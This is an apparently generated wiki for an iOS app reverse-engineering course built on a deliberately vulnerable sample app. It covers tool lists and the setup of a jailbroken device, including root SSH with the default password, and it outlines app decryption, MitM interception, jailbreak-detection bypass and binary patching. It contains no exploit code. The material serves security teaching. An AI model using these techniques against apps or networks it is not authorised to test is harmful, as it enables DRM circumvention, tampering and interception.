# Page: RE-iOS-Apps Overview

# RE-iOS-Apps Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Introduction.md](Introduction.md)
- [README.md](README.md)

</details>



## Purpose and Scope

This document provides an overview of the RE-iOS-Apps repository, a comprehensive course designed to teach iOS application reverse engineering. The course covers practical techniques for analyzing and exploiting real-world vulnerabilities found in production iOS applications. Rather than focusing on theoretical concepts, RE-iOS-Apps demonstrates actual vulnerabilities discovered in App Store applications, using a custom-built sample application called "CoinZa" that incorporates these security issues.

This overview introduces the course structure, key concepts, and learning path. For detailed setup instructions, see [Getting Started](#2). For specific reverse engineering techniques, refer to the [iOS Reverse Engineering Process](#3).

Sources: [README.md:1-9]()

## Course Structure

RE-iOS-Apps is divided into 5 core modules that progressively build knowledge and skills in iOS application reverse engineering:

```mermaid
graph TD
    A["RE-iOS-Apps Course"]
    A --> B["Prerequisites & Introduction"]
    B --> C["Module 1: Environment Setup"]
    C --> D["Module 2: Decrypting iOS Applications"]
    D --> E["Module 3: Static Analysis"]
    E --> F["Module 4: Dynamic Analysis & Exploitation"]
    F --> G["Module 5: Binary Patching"]
    G --> H["Final Thoughts & Resources"]
```

Each module provides step-by-step instructions for a specific phase of the reverse engineering process, enabling both beginners and experienced developers to follow along.

Sources: [README.md:7-25](), [Introduction.md:1-21]()

## Module Descriptions

### Prerequisites and Introduction
Establishes the foundation for the course, covering basic requirements and introducing key concepts in iOS application security. This section clarifies what will and won't be covered in the course, setting clear expectations.

### Module 1: Environment Setup
Provides detailed instructions for configuring a proper iOS reverse engineering environment, including the installation and configuration of necessary tools based on iOS version compatibility.

### Module 2: Decrypting iOS Applications
Explains various methods and tools for decrypting iOS applications from the App Store. Different approaches are covered based on iOS version compatibility:

| iOS Version | Primary Decryption Tools |
|-------------|--------------------------|
| iOS < 11    | Clutch                   |
| iOS 11.x    | bfinject                 |
| iOS 12.x    | frida-ios-dump           |
| iOS 8-13    | Bagbak                   |

### Module 3: Static Analysis
Covers techniques for examining an application's code, resources, and configuration without executing it. This includes analyzing:
- App structure and frameworks
- Class and method implementations
- Configuration files
- Security settings

### Module 4: Dynamic Analysis and Exploitation
Explores methods for analyzing applications during runtime and exploiting discovered vulnerabilities. Key focus areas include:
- URL scheme injection
- Cross-Site Scripting (XSS) vulnerabilities
- Man-in-the-Middle (MitM) attacks
- Runtime manipulation using tools like Cycript and Frida
- Jailbreak detection bypass

### Module 5: Binary Patching
Demonstrates techniques for modifying iOS application binaries to change functionality or bypass security controls, with a focus on using Hopper Disassembler.

### Final Thoughts and Resources
Provides concluding insights and additional reference materials for continued learning in iOS application security.

Sources: [README.md:15-25](), [Introduction.md:9-19]()

## RE-iOS-Apps Workflow

The following diagram illustrates the complete iOS reverse engineering workflow covered in this course:

```mermaid
flowchart TD
    A["App Store iOS Application"] --> B["Jailbroken Device (Module 1)"]
    B --> C["App Decryption (Module 2)"]
    C --> D["Decrypted IPA File"]
    
    D --> E["Static Analysis (Module 3)"]
    B --> F["Dynamic Analysis (Module 4)"]
    D --> G["Binary Patching (Module 5)"]
    
    E --> H["Vulnerability Discovery"]
    F --> H
    G --> I["Security Control Bypass"]
    
    subgraph "Analysis Techniques"
        E --- E1["Class & Method Analysis"]
        E --- E2["Configuration Review"]
        E --- E3["Binary Disassembly"]
        
        F --- F1["URL Scheme Testing"]
        F --- F2["WebView Testing"]
        F --- F3["Network Interception"]
        F --- F4["Runtime Manipulation"]
        
        G --- G1["Assembly Modification"]
        G --- G2["Binary Repackaging"]
    end
```

This workflow demonstrates how the different modules interconnect and build upon each other to form a comprehensive reverse engineering process.

Sources: [README.md:7-9](), [Introduction.md:4-7]()

## Case Study: CoinZa Application

The course uses a custom-built iOS application called "CoinZa" which contains vulnerabilities commonly found in production applications. This sample app serves as a practical learning tool throughout the course.

```mermaid
graph TD
    A["CoinZa iOS Application"]
    
    A --> B["Security Vulnerabilities"]
    
    B --> C["Configuration Issues"]
    B --> D["Implementation Flaws"]
    B --> E["Third-party Library Issues"]
    
    C --> C1["Firebase Admin SDK Exposure"]
    C --> C2["Hardcoded Encryption Keys"]
    C --> C3["App Transport Security Disabled"]
    C --> C4["Custom URL Scheme Mishandling"]
    
    D --> D1["Insecure WebView Implementation"]
    D --> D2["Weak Jailbreak Detection"]
    D --> D3["Client-side Validation of Pro Status"]
    
    E --> E1["AFNetworking 2.5.1 SSL Validation Bug"]
    
    subgraph "Exploitation Techniques"
        C4 --- T1["URL Scheme Injection"]
        D1 --- T2["Cross-Site Scripting"]
        C3 & E1 --- T3["Man-in-the-Middle Attack"]
        D2 & D3 --- T4["Runtime Manipulation"]
        D2 --- T5["Binary Patching"]
    end
```

The CoinZa application demonstrates vulnerabilities including exposed credentials, insecure data storage, weak encryption, URL scheme injection points, and more. Each module uses this application to show the practical application of reverse engineering techniques.

Sources: [README.md:3-5](), [Introduction.md:3-4]()

## Tools Ecosystem

The course covers a comprehensive set of tools for iOS application reverse engineering:

| Category | Tools | Purpose |
|----------|-------|---------|
| **Environment Setup** | iTunnel, Cydia Impactor | SSH over USB, App installation |
| **Decryption** | Clutch, bfinject, frida-ios-dump, Bagbak | Extract decrypted IPA from jailbroken device |
| **Static Analysis** | Hopper Disassembler, Ghidra, class-dump-z, momdec | Binary analysis, class extraction |
| **Dynamic Analysis** | Cycript, Frida, Bettercap | Runtime manipulation, network interception |
| **Binary Patching** | Hopper Disassembler | Modify assembly instructions |

These tools form the backbone of the practical work performed throughout the course modules.

Sources: [README.md:7-9]()

## Intended Audience

This course is designed for:

1. Security researchers interested in iOS application vulnerabilities
2. iOS developers looking to improve their application security
3. Penetration testers expanding into mobile application testing
4. Anyone interested in understanding how iOS applications can be reverse engineered

The course assumes basic knowledge of iOS development concepts but does not require advanced expertise in assembly language or low-level iOS internals.

Sources: [Introduction.md:9-17]()

## What Is Not Covered

The course explicitly excludes the following topics:

- How to jailbreak iOS devices
- iOS operating system exploitation
- Tweak development for jailbroken devices
- Mobile backend API hacking
- In-depth ARM assembly language

These limitations help maintain the course's focus on iOS application reverse engineering rather than broader iOS security topics.

Sources: [Introduction.md:9-17]()

## Getting Started

To begin the course, it's recommended to:

1. Review the [Prerequisites](#2.1) section to ensure you have the necessary knowledge and tools
2. Set up your [Environment](#2.2) according to the instructions in Module 1
3. Follow each module sequentially, as concepts build upon previous modules

Note that Module 2 requires a jailbroken device, but you can temporarily skip this module and return to it when you obtain access to a jailbroken device.

Sources: [Introduction.md:19-21]()

---

# Page: Getting Started

# Getting Started

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-1/README.md](Module-1/README.md)
- [Prerequisites.md](Prerequisites.md)

</details>



This page outlines the preliminary steps needed to begin iOS reverse engineering work. It provides an overview of the hardware, software, and knowledge requirements, as well as the setup process for different iOS versions. For detailed information about specific requirements, see [Prerequisites](#2.1). For comprehensive step-by-step setup instructions, see [Environment Setup](#2.2).

## iOS Reverse Engineering Prerequisites Overview

Before you can start reverse engineering iOS applications, you need to prepare your environment with the necessary hardware, software tools, and basic knowledge.

```mermaid
graph TD
    subgraph "iOS_RE_Prerequisites"
        H["Hardware Requirements"] --> H1["Mac Computer"]
        H --> H2["Jailbroken iOS Device"]
        H --> H3["Lightning Cable"]
        
        S["Software Requirements"] --> S1["Development Tools"]
        S1 --> S1a["Xcode"]
        
        S --> S2["Reverse Engineering Tools"]
        S2 --> S2a["Hopper/IDA/Ghidra"]
        S2 --> S2b["class-dump-z"]
        S2 --> S2c["momdec"]
        
        S --> S3["Runtime Analysis Tools"]
        S3 --> S3a["Cycript"]
        S3 --> S3b["Frida"]
        
        S --> S4["Network Tools"]
        S4 --> S4a["Bettercap"]
        S4 --> S4b["iTunnel"]
        
        S --> S5["App Installation/Decryption"]
        S5 --> S5a["Cydia Impactor"]
        S5 --> S5b["Clutch/bfinject/frida-ios-dump"]
        
        K["Knowledge Requirements"] --> K1["Objective-C/Swift"]
        K --> K2["SSH/SCP Basics"]
        K --> K3["JavaScript/HTML"]
        K --> K4["ARM Understanding"]
        K --> K5["MitM Concepts"]
    end
```

Sources: [Prerequisites.md:1-18](), [Module-1/README.md:7-21]()

## iOS Version-Specific Setup Process

The required tools and setup process vary depending on your iOS device version. This diagram illustrates the different setup paths and tools needed based on iOS version.

```mermaid
flowchart TD
    Start["Begin Setup Process"] --> Computer["Computer Setup"]
    Computer --> iTunnel["Install iTunnel"]
    Computer --> CydiaImpactor["Install Cydia Impactor"]
    Computer --> Hopper["Install Hopper/Ghidra"]
    Computer --> AnalysisTools["Install Cycript, Frida, Bettercap,\nclass-dump-z, momdec"]
    
    AnalysisTools --> iOS_Version{"Determine iOS Version"}
    
    iOS_Version -->|"iOS < 11"| iOS10["iOS 10.x Setup"]
    iOS_Version -->|"iOS 11.x"| iOS11["iOS 11.x Setup"]
    iOS_Version -->|"iOS 12.x"| iOS12["iOS 12.x Setup"]
    
    iOS10 --> Clutch["Install Clutch"]
    iOS10 --> CydiaTools["Via Cydia:\n- cycript\n- Apple File Conduit \"2\"\n- frida"]
    
    iOS11 --> bfinject["Install bfinject"]
    iOS11 --> SSH_USB11["Setup SSH over USB:\niTunnel port 2222->22"]
    iOS11 --> JB_Folder["Create /jb/bfinject folder"]
    iOS11 --> Extract["Extract bfinject.tar"]
    
    iOS12 --> frida_ios_dump["Install frida-ios-dump"]
    iOS12 --> Dependencies["Install Python dependencies"]
    iOS12 --> CydiaFrida["Install frida via Cydia"]
    
    Clutch & CydiaTools --> Verify10["Verify iOS 10.x Setup"]
    Extract --> Verify11["Verify iOS 11.x Setup"]
    CydiaFrida --> Verify12["Verify iOS 12.x Setup"]
    
    Verify10 & Verify11 & Verify12 --> Complete["Setup Complete"]
```

Sources: [Module-1/README.md:7-99]()

## Tool Ecosystem for iOS Reverse Engineering

iOS reverse engineering requires various specialized tools that work together in an ecosystem. Here's how these tools relate to each other and the iOS reverse engineering process:

```mermaid
graph TD
    subgraph "iOS_RE_Toolchain"
        ConnectivityLayer["Connectivity Layer"] --> iTunnel["iTunnel (SSH over USB)"]
        iTunnel --> SSH["SSH Connection port 2222->22"]
        
        DecryptionLayer["Decryption Layer"] --> iOS_Version2{"iOS Version"}
        iOS_Version2 -->|"iOS < 11"| Clutch["Clutch"]
        iOS_Version2 -->|"iOS 11.x"| bfinject["bfinject"]
        iOS_Version2 -->|"iOS 12.x"| frida_ios_dump["frida-ios-dump"]
        
        AnalysisLayer["Analysis Layer"]
        
        AnalysisLayer --> StaticAnalysis["Static Analysis"]
        StaticAnalysis --> Hopper["Hopper Disassembler"]
        StaticAnalysis --> Ghidra["Ghidra"]
        StaticAnalysis --> class_dump_z["class-dump-z"]
        StaticAnalysis --> momdec["momdec (CoreData models)"]
        
        AnalysisLayer --> DynamicAnalysis["Dynamic Analysis"]
        DynamicAnalysis --> Cycript["Cycript"]
        DynamicAnalysis --> Frida["Frida"]
        
        AnalysisLayer --> NetworkAnalysis["Network Analysis"]
        NetworkAnalysis --> Bettercap["Bettercap (MitM)"]
    end
    
    Clutch & bfinject & frida_ios_dump --> IPA["Decrypted IPA File"]
    IPA --> StaticAnalysis
    SSH --> DynamicAnalysis
    SSH --> NetworkAnalysis
```

Sources: [Module-1/README.md:7-30]()

## Setting Up SSH Over USB

SSH over USB is a crucial connection method for iOS reverse engineering that allows secure communication with your jailbroken device without relying on Wi-Fi. This diagram illustrates the SSH over USB connection setup:

```mermaid
sequenceDiagram
    participant Computer
    participant iTunnel as "iTunnel (Port Forwarding)"
    participant iOS_Device as "iOS Device"
    
    Computer->>iOS_Device: Connect via Lightning cable
    Computer->>iTunnel: Start with parameters
    Note over iTunnel: itnl --lport 2222 --iport 22
    iTunnel->>iOS_Device: Forward connection to port 22
    Computer->>iTunnel: ssh -p 2222 root@localhost
    iTunnel->>iOS_Device: Forward SSH connection
    iOS_Device->>Computer: Request password
    Note over Computer,iOS_Device: Default password: alpine
    Computer->>iOS_Device: Send password
    iOS_Device->>Computer: Establish SSH session
```

Sources: [Module-1/README.md:43-72]()

## Tool Installation Requirements

The following table summarizes the tools required for iOS reverse engineering and where they need to be installed:

| Tool | Installation Location | iOS Version Compatibility | Purpose |
|------|----------------------|---------------------------|---------|
| iTunnel | Computer | All | SSH over USB connection |
| Cydia Impactor | Computer | All | Installing apps signed with developer certificate |
| Hopper/Ghidra | Computer | All | Disassembling and analyzing binaries |
| Cycript | Computer & Device | All | Runtime code manipulation |
| Frida | Computer & Device | All | Runtime scripting and instrumentation |
| Bettercap | Computer | All | Man-in-the-Middle attacks |
| class-dump-z | Computer | All | Dumping Objective-C class information |
| momdec | Computer | All | Decompiling CoreData models |
| Clutch | Device | iOS 10.x | App decryption |
| bfinject | Device | iOS 11.x | App decryption and instrumentation |
| frida-ios-dump | Computer | iOS 12.x | App decryption using Frida |
| Apple File Conduit "2" | Device | iOS < 11 | File system access |

Sources: [Module-1/README.md:7-99]()

## Next Steps

Once your environment is properly set up with all the necessary tools, you can proceed to the iOS reverse engineering process, starting with [Decrypting iOS Applications](#3.1). The setup described on this page only needs to be performed once per device, although you may need to re-jailbreak your device after restarts depending on your jailbreak type.

For a comprehensive overview of the entire reverse engineering process, see [iOS Reverse Engineering Process](#3).

Sources: [Module-1/README.md:101-106]()

---

# Page: Prerequisites

# Prerequisites

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Prerequisites.md](Prerequisites.md)

</details>



## Purpose and Scope

This document details the hardware, software, and technical knowledge required before beginning iOS application reverse engineering. While the requirements listed here are not all strictly mandatory, having access to these tools and familiarity with these concepts will significantly enhance your iOS reverse engineering experience. For information about setting up your environment after acquiring these prerequisites, see [Environment Setup](#2.2).

## Hardware Requirements

The following hardware components are recommended for effective iOS application reverse engineering:

| Hardware | Description | Importance |
|----------|-------------|------------|
| Computer (Mac preferred) | While most tools used in this course have Windows alternatives, a Mac provides the most seamless experience, especially for Xcode which is Mac-only | Recommended |
| Jailbroken iOS Device | An iPhone, iPad, or iPod running iOS 10 or above that has been jailbroken | Essential |
| Lightning Cable | For connecting your iOS device to your computer | Essential |

A jailbroken device is crucial as it provides the elevated permissions needed to access protected parts of the iOS filesystem and perform runtime manipulations.

Sources: [Prerequisites.md:5-7]()

## Software Requirements

The following software tools are essential for iOS reverse engineering:

| Software | Purpose | Notes |
|----------|---------|-------|
| Xcode | Apple's integrated development environment | Includes iOS SDKs and development tools |
| SSH/SCP Client | For remote access to your iOS device | Standard on macOS; alternatives available for Windows |
| ARM Disassembler | For analyzing application binaries | Options include: IDA Pro, Hopper Disassembler, or Ghidra (free) |

Note that Hopper's trial version is sufficient for most exercises in this course, and Ghidra is a free, open-source alternative to commercial disassemblers.

Sources: [Prerequisites.md:8-11]()

## Knowledge Requirements

While this course is designed for beginners, familiarity with the following concepts will help you navigate the material more effectively:

| Knowledge Area | Relevance to iOS Reverse Engineering |
|---------------|-------------------------------------|
| Objective-C/Swift | The primary programming languages used in iOS application development |
| JavaScript | Used in WebView-based exploits and some dynamic analysis tools |
| HTML | Often used alongside JavaScript in WebView exploitation |
| Man-in-the-Middle Attacks | Core concept for network traffic interception and analysis |
| SSH/SCP Usage | Required for transferring files to/from jailbroken devices |

The course provides detailed explanations for each topic, so don't worry if you're unfamiliar with some of these concepts.

Sources: [Prerequisites.md:12-16]()

## iOS Reverse Engineering Prerequisites Flow

```mermaid
flowchart TD
    subgraph "Hardware Requirements"
        H1["Mac Computer (Preferred)"]
        H2["Jailbroken iOS Device (iOS 10+)"]
        H3["Lightning Cable"]
    end

    subgraph "Software Requirements"
        S1["Xcode & Developer Tools"]
        S2["SSH/SCP Client"]
        S3["ARM Disassembler"]
        S4["Decryption Tools"]
    end

    subgraph "Knowledge Requirements"
        K1["Objective-C/Swift"]
        K2["JavaScript & HTML"]
        K3["SSH/SCP Usage"]
        K4["MitM Attack Concepts"]
    end

    H1 --> S1
    H2 --> R1["iOS App Decryption"]
    H2 --> R2["Dynamic Analysis"]
    H3 --- R3["Device Connectivity"]
    
    S1 --> R4["iOS SDK Reference"]
    S2 --> R3
    S3 --> R5["Binary Analysis"]
    S4 --> R1
    
    K1 --> R6["Code Comprehension"]
    K2 --> R7["WebView Exploitation"]
    K3 --> R8["File Transfer"]
    K4 --> R9["Network Analysis"]
    
    R1 & R2 & R3 & R4 & R5 & R6 & R7 & R8 & R9 --> RE["iOS Reverse Engineering Process"]
```

This diagram illustrates how the various prerequisites feed into the iOS reverse engineering process, showing the relationship between hardware, software, and knowledge requirements.

Sources: [Prerequisites.md:3-18]()

## Relationship Between Tools and Skills

```mermaid
graph TD
    subgraph "iOS App Analysis Path"
        A["Encrypted iOS App"] --> B["Jailbroken Device"]
        B --> C["Decrypted App Binary"]
        C --> D1["Static Analysis"]
        C --> D2["Dynamic Analysis"]
        B --> D2
    end
    
    subgraph "Required Tools"
        T1["Xcode"]
        T2["SSH/SCP Client"]
        T3["ARM Disassembler (Hopper/IDA/Ghidra)"]
        T4["Decryption Tools"]
    end
    
    subgraph "Required Knowledge"
        K1["Objective-C/Swift"]
        K2["JavaScript & HTML"]
        K3["ARM Assembly"]
        K4["MitM Concepts"]
    end
    
    B --- T2
    T2 --- C
    T4 --- C
    D1 --- T3
    T1 --- K1
    D1 --- K1
    D1 --- K3
    D2 --- K2
    D2 --- K4
```

This diagram maps the relationship between the tools and knowledge requirements against the typical workflow of iOS app analysis, showing which skills and tools are needed at each stage.

Sources: [Prerequisites.md:3-18]()

## Conclusion

The prerequisites outlined in this document serve as foundational requirements for beginning iOS application reverse engineering. While having all these tools and knowledge areas is ideal, the course provides step-by-step instructions that will guide you through each process, even if you're not familiar with some concepts.

The most essential requirements are:
1. A jailbroken iOS device
2. A computer (preferably Mac) with the necessary software
3. Curiosity and willingness to learn

For details on how to set up your environment with these prerequisites, proceed to the [Environment Setup](#2.2) page.

Sources: [Prerequisites.md:17-18]()

---

# Page: Environment Setup

# Environment Setup

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-1/README.md](Module-1/README.md)

</details>



## Purpose and Scope

This document provides step-by-step instructions for setting up a reverse engineering environment for iOS applications. It covers the installation and configuration of essential tools on both your computer and jailbroken iOS device. These tools enable application decryption, static analysis, and dynamic analysis of iOS applications. For information on hardware and knowledge prerequisites, see [Prerequisites](#2.1).

Sources: [Module-1/README.md:1-5]()

## Environment Setup Overview

The iOS reverse engineering environment consists of tools installed on both your computer and jailbroken iOS device, with specific requirements based on your device's iOS version.

```mermaid
flowchart TD
    subgraph "Computer Setup"
        computerTools["Computer Tools"]
        computerTools --> iTunnel["iTunnel (SSH over USB)"]
        computerTools --> CydiaImpactor["Cydia Impactor (App Installation)"]
        computerTools --> ReverseTools["Reverse Engineering Tools"]
        computerTools --> RuntimeTools["Runtime Analysis Tools"]
        
        ReverseTools --> Hopper["Hopper Disassembler"]
        ReverseTools --> Ghidra["Ghidra"]
        ReverseTools --> classDumpZ["class-dump-z (Objc Classes)"]
        ReverseTools --> momdec["momdec (CoreData Models)"]
        
        RuntimeTools --> Cycript["Cycript (Console)"]
        RuntimeTools --> Frida["Frida (Scripting)"]
        RuntimeTools --> Bettercap["Bettercap (MitM)"]
    end
    
    subgraph "iOS Device Setup"
        iOSTools["iOS Device Tools"]
        iOSTools --> iOSVersion{"iOS Version"}
        
        iOSVersion -->|"< 11.0"| iOSLt11["iOS < 11.0"]
        iOSVersion -->|"11.x"| iOS11["iOS 11.x"]
        iOSVersion -->|"12.x"| iOS12["iOS 12.x"]
        
        iOSLt11 --> ClutchOld["Clutch (Decryption)"]
        iOSLt11 --> CycriptDevice["Cycript"]
        iOSLt11 --> FridaDevice["Frida"]
        iOSLt11 --> AFC2["Apple File Conduit 2"]
        
        iOS11 --> bfinject["bfinject"]
        
        iOS12 --> fridaIosDump["frida-ios-dump"]
        iOS12 --> FridaDevice12["Frida"]
    end
    
    computerTools <==>|"SSH over USB"| iOSTools
```

Sources: [Module-1/README.md:7-32](), [Module-1/README.md:57-99]()

## Tools Installation on Your Computer

Install the following tools on your computer to perform reverse engineering tasks:

| Tool | Purpose | Installation / Download |
|------|---------|--------------------------|
| iTunnel | SSH over USB connection | Download from [Google Code Archive](https://code.google.com/archive/p/iphonetunnel-usbmuxconnectbyport/downloads) |
| Cydia Impactor | Install iOS apps signed with developer certificate | Download from [cydiaimpactor.com](http://www.cydiaimpactor.com/) |
| Hopper | Disassemble, decompile, debug ARM applications | Install from [hopperapp.com](https://www.hopperapp.com/) |
| Cycript | Runtime manipulation via interactive console | Download from [cycript.org](http://www.cycript.org/) |
| Frida | Runtime scripting and instrumentation | `sudo pip install frida-tools` |
| Bettercap | Man-in-the-Middle attacks | Install from [bettercap.org](https://www.bettercap.org/installation/) |
| class-dump-z | Dump Objective-C classes | Download from [Google Code Archive](https://code.google.com/archive/p/networkpx/downloads) |
| momdec | Decompile CoreData models | Download from [GitHub](https://github.com/atomicbird/momdec) |
| Ghidra | Reverse engineering tool | Download from [ghidra-sre.org](https://ghidra-sre.org/) |

Additionally, install the following iOS version-specific tools:

### For iOS 10.x Devices
- **Clutch**: Download the latest release from [GitHub](https://github.com/KJCracks/Clutch/releases)

### For iOS 11.x Devices
- **bfinject**: Download `bfinject.tar` from [GitHub](https://github.com/BishopFox/bfinject)

### For iOS 12.x Devices
- **frida-ios-dump**: Download from [GitHub](https://github.com/AloneMonkey/frida-ios-dump)
- Install dependencies: `sudo pip install -r requirements.txt --upgrade`

Sources: [Module-1/README.md:7-31]()

## iOS Device Setup

The setup process varies based on your device's iOS version. All setups require a jailbroken device.

```mermaid
sequenceDiagram
    participant Computer
    participant iDevice as "iOS Device"
    participant Cydia as "Cydia Package Manager"
    
    alt iOS < 11.0
        iDevice->>Cydia: Install Cycript
        iDevice->>Cydia: Install Apple File Conduit "2"
        iDevice->>Cydia: Install Frida from build.frida.re source
        Computer->>iDevice: Connect via USB
        Computer->>Computer: Run iTunnel (port forwarding)
        Computer->>iDevice: SSH into device
        Note over Computer,iDevice: Check/install SSH client if needed
    else iOS 11.x
        Computer->>iDevice: Connect via USB
        Computer->>Computer: Run iTunnel (port forwarding)
        Computer->>iDevice: SSH into device
        iDevice->>iDevice: Create /jb folder
        iDevice->>iDevice: Create /jb/bfinject folder
        Computer->>iDevice: Copy bfinject.tar to device
        iDevice->>iDevice: Extract bfinject.tar
    else iOS 12.x
        iDevice->>Cydia: Install Frida from build.frida.re source
        Computer->>iDevice: Connect via USB
        Computer->>Computer: Run iTunnel (port forwarding)
        Computer->>iDevice: SSH into device
    end
```

### For iOS < 11.0 Devices

1. Open Cydia and install the following packages:
   - `cycript`
   - `Apple File Conduit "2"`
   - `frida` (from source: https://build.frida.re)

2. Verify SSH access:
   - Connect your device to your computer
   - On your computer, run iTunnel: `itnl --lport 2222 --iport 22`
   - In a new terminal window, SSH into your device: `ssh -p 2222 root@localhost`
   - The default password is usually `alpine` (recommended to change it)

Sources: [Module-1/README.md:32-56]()

### For iOS 11.x Devices

1. Connect your device to your computer
2. On your computer, run iTunnel: `itnl --lport 2222 --iport 22`
3. SSH into your device: `ssh -p 2222 root@localhost` (default password: `alpine`)
4. On the device:
   ```bash
   cd / && mkdir jb
   mkdir /jb/bfinject && cd /jb/bfinject
   ```
5. In a new terminal window on your computer, copy bfinject to the device:
   ```bash
   scp -P 2222 ~/Downloads/bfinject.tar root@localhost:/jb/bfinject
   ```
6. On the device, extract the tar file:
   ```bash
   tar xvf bfinject.tar
   ```

Sources: [Module-1/README.md:58-92]()

### For iOS 12.x Devices

1. Open Cydia and install `frida`:
   - Go to the `Sources` tab
   - Add source: https://build.frida.re
   - Search for and install `frida`

2. Connect your device and set up SSH access the same way as with iOS 11.x devices

Sources: [Module-1/README.md:93-99]()

## SSH Over USB Setup

SSH over USB is essential for secure communication with your iOS device. It works by forwarding local connections to your device through USB.

```mermaid
graph LR
    subgraph "Computer"
        Terminal["Terminal"]
        iTunnel["iTunnel Process\nLocal port: 2222\niPhone port: 22"]
        SSHClient["SSH Client\nConnects to: localhost:2222"]
    end
    
    subgraph "iOS Device"
        SSHServer["SSH Server\nListening on port 22"]
    end
    
    Terminal -->|"Starts"| iTunnel
    SSHClient -->|"Connects to"| iTunnel
    iTunnel -->|"Forwards through USB"| SSHServer
```

### Setup Process

1. Connect your iOS device to your computer via USB
2. On your computer, run iTunnel to set up port forwarding:
   ```bash
   itnl --lport 2222 --iport 22
   ```
   - `lport`: Local port on your computer (can be any available port)
   - `iport`: iOS device port (22 for SSH)

3. In a new terminal window, connect to your device:
   ```bash
   ssh -p 2222 root@localhost
   ```
   - Default password is usually `alpine`
   - For security, it's recommended to change this password

Sources: [Module-1/README.md:43-56](), [Module-1/README.md:60-72]()

## Version-Specific Decryption Tools

Different iOS versions require different tools for app decryption:

| iOS Version | Recommended Tool | Installation Location | Notes |
|-------------|------------------|------------------------|-------|
| iOS < 11.0 | Clutch | Computer | Transfer to device via SSH |
| iOS 11.x | bfinject | iOS device (in /jb/bfinject) | Allows use of Cycript and Clutch |
| iOS 12.x | frida-ios-dump | Computer | Requires Frida on device |
| iOS 8-13 | Bagbak | Computer | Alternative option |

Sources: [Module-1/README.md:22-30]()

## Troubleshooting

### Missing SSH Client on iOS < 11.0
- Some jailbreak tools for iOS < 11.0 might not include an SSH client
- Test SSH connectivity as described in the "SSH Over USB Setup" section
- If SSH access fails, you may need to [install an SSH client manually](https://ivrodriguez.com/installing-dropbear-ssh-on-ios-10-3-3/)

### Jailbreak State
- On tethered and semi-tethered jailbreaks, you'll need to re-jailbreak your device after every restart
- The jailbreak exploit is not persisted after reboot
- Your installed tools will remain on the device even after losing jailbreak state

Sources: [Module-1/README.md:41-56](), [Module-1/README.md:101-106]()

## Practical Workflow

The following diagram shows how the tools interact in a typical iOS reverse engineering workflow:

```mermaid
graph TD
    subgraph "Step 1: Establish Connection"
        Connect["Connect iOS Device to Computer"]
        iTunnel["Start iTunnel for SSH over USB"]
        SSH["SSH into iOS Device"]
    end
    
    subgraph "Step 2: Decrypt Application"
        DecryptApp["Decrypt App using Version-Specific Tool"]
        TransferApp["Transfer Decrypted IPA to Computer"]
    end
    
    subgraph "Step 3: Static Analysis"
        ExtractIPA["Extract IPA Contents"]
        ClassDump["Use class-dump-z to Analyze Classes"]
        Disassemble["Disassemble with Hopper/Ghidra"]
        CoreData["Analyze CoreData with momdec"]
    end
    
    subgraph "Step 4: Dynamic Analysis"
        InstallApp["Install App on Device"]
        Cycript["Use Cycript for Runtime Inspection"]
        Frida["Use Frida for Function Hooking"]
        MitM["Perform MitM with Bettercap"]
    end
    
    Connect --> iTunnel
    iTunnel --> SSH
    SSH --> DecryptApp
    DecryptApp --> TransferApp
    TransferApp --> ExtractIPA
    ExtractIPA --> ClassDump
    ExtractIPA --> Disassemble
    ExtractIPA --> CoreData
    ExtractIPA --> InstallApp
    InstallApp --> Cycript
    InstallApp --> Frida
    InstallApp --> MitM
```

Sources: [Module-1/README.md:1-106]()

## Conclusion

With the environment properly set up on both your computer and iOS device, you're ready to begin the iOS application reverse engineering process. The next steps involve app decryption, followed by static and dynamic analysis. For details on the decryption process, see [Decrypting iOS Applications](#3.1).

Sources: [Module-1/README.md:101-106]()

---

# Page: iOS Reverse Engineering Process

# iOS Reverse Engineering Process

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-2/README.md](Module-2/README.md)
- [Module-3/README.md](Module-3/README.md)
- [Module-4/README.md](Module-4/README.md)
- [Module-5/README.md](Module-5/README.md)

</details>



## Purpose and Scope

This document provides a comprehensive overview of the iOS application reverse engineering workflow. It covers the end-to-end process from decrypting iOS applications to analyzing and modifying their behavior through binary patching. This guide serves as a technical reference for security researchers, developers, and penetration testers who need to understand iOS application internals.

For environment setup and prerequisites, see [Getting Started](#2) and [Prerequisites](#2.1). For specific vulnerability exploitation techniques, see [Dynamic Analysis and Exploitation](#3.3).

## Reverse Engineering Process Overview

The iOS reverse engineering process follows a systematic approach that progresses through four main phases: decryption, static analysis, dynamic analysis, and binary patching.

```mermaid
flowchart TD
    A["Encrypted iOS Application"] --> B["Decryption Phase"]
    B --> C["Static Analysis Phase"]
    C --> D["Dynamic Analysis Phase"]
    D --> E["Binary Patching Phase"]
    
    subgraph "Decryption Phase"
        B1["Select Decryption Tool\nbased on iOS Version"]
        B2["Execute Decryption\n(Clutch/bfinject/frida-ios-dump/Bagbak)"]
        B3["Obtain Decrypted IPA"]
        B1 --> B2 --> B3
    end
    
    subgraph "Static Analysis Phase"
        C1["Extract IPA Contents"]
        C2["Analyze Configuration Files\n(Info.plist, JSONs)"]
        C3["Review 3rd Party Frameworks"]
        C4["Dump Classes\n(class-dump-z)"]
        C5["Disassemble Binary\n(Hopper/Ghidra)"]
        C1 --> C2
        C1 --> C3
        C1 --> C4
        C1 --> C5
    end
    
    subgraph "Dynamic Analysis Phase"
        D1["URL Scheme Testing"]
        D2["WebView/JavaScript Injection"]
        D3["Network Traffic Analysis"]
        D4["Runtime Manipulation\n(Cycript/Frida)"]
        D1 & D2 & D3 & D4 --> D5["Vulnerability Identification"]
    end
    
    subgraph "Binary Patching Phase"
        E1["Identify Target Functions"]
        E2["Modify Assembly Instructions"]
        E3["Generate Patched Binary"]
        E4["Repackage and Install App"]
        E1 --> E2 --> E3 --> E4
    end
    
    B --> B1
    C --> C1
    D --> D1 & D2 & D3 & D4
    E --> E1
```

Sources: [Module-2/README.md](), [Module-3/README.md](), [Module-4/README.md](), [Module-5/README.md]()

## Decryption Phase

### iOS Application Encryption

All applications downloaded from the Apple App Store are encrypted using Apple's FairPlay DRM technology. Before any analysis can be performed, the application must be decrypted. This is possible because iOS must decrypt the application in memory to execute it.

### Decryption Tools and Techniques

